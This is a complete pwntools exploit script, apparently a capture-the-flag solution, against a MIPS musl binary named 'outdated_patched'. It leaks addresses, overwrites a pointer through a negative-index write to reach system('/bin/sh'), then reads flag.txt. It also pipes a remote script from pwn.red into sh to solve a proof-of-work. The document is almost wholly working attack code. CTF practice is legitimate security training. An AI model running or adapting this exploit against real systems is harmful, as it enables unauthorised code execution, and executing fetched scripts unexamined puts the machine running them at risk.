from pwn import *
import sys
import subprocess
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./outdated_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)
ld = ELF("./ld-musl-mipsr6el-sf.so.1", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sl(_data):
    chall.sendline(_data)

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def solve_pow(token: str) -> str:
    out = subprocess.check_output(
    f"curl -sSfL https://pwn.red/pow | sh -s {token}",
    shell=True, text=True
)
    print(out)
    return out

def main():
    if len(sys.argv) == 3:
        chall.recvuntil(b'| sh -s ')
        token = chall.recvline().strip().decode()
        log.info(f"token: {token}")
        print("Solving POW...")
        sla(b'solution: ', solve_pow(token).strip())
        print("POW solved!")
    chall.recvuntil(b'helpful information: ')
    main = int(chall.recvline().strip(), 16)
    log.info(f"main: {hex(main)}")
    puts_blue = main - 0x80
    libc_start_main_addr = main + 0x1f67c
    payload = b''
    for i in range(0x50 >> 2):
        if i == 0:
            payload += p(libc_start_main_addr - 0x118c, 32)
            continue
        if i == 9:
            payload += p(main, 32)
            continue
        if i == 0x13:
            payload += p(puts_blue, 32)
            continue
        payload += p(0xdead0000 + (i << 4), 32)
    sla(b'your game?\n', payload)
    sla(b'level do you want to change?', str(-0x30 // 4).encode())
    sla(b'to set for this level?', str(main + 0x276c0 & 0xffff).encode())
    chall.recvuntil(b'.\n')
    chall.recvuntil(b'\x1b[34m')
    ld.address = int.from_bytes(chall.recv(4), 'little') - 0x25924
    log.info(f"ld address: {hex(ld.address)}")
    binsh = main + 0x1f710
    payload = b''
    for i in range(0x50 >> 2):
        if i == 0:
            payload += p(binsh - 0x118c, 32)
            continue
        if i == 8:
            payload += b'/bin/sh\x00'
            continue
        if i == 9:
            continue
        if i == 0x13:
            payload += p(ld.sym['system'], 32)
            continue
        payload += p(0xdead0000 + (i << 4), 32)
    sla(b'your game?\n', payload)
    sla(b'level do you want to change?', str(-0x30 // 4).encode())
    sla(b'to set for this level?', str(main + 0x276c0 & 0xffff).encode())
    sleep(1)
    sl(b'cat flag.txt')
    check()

if __name__ == "__main__":
    main()
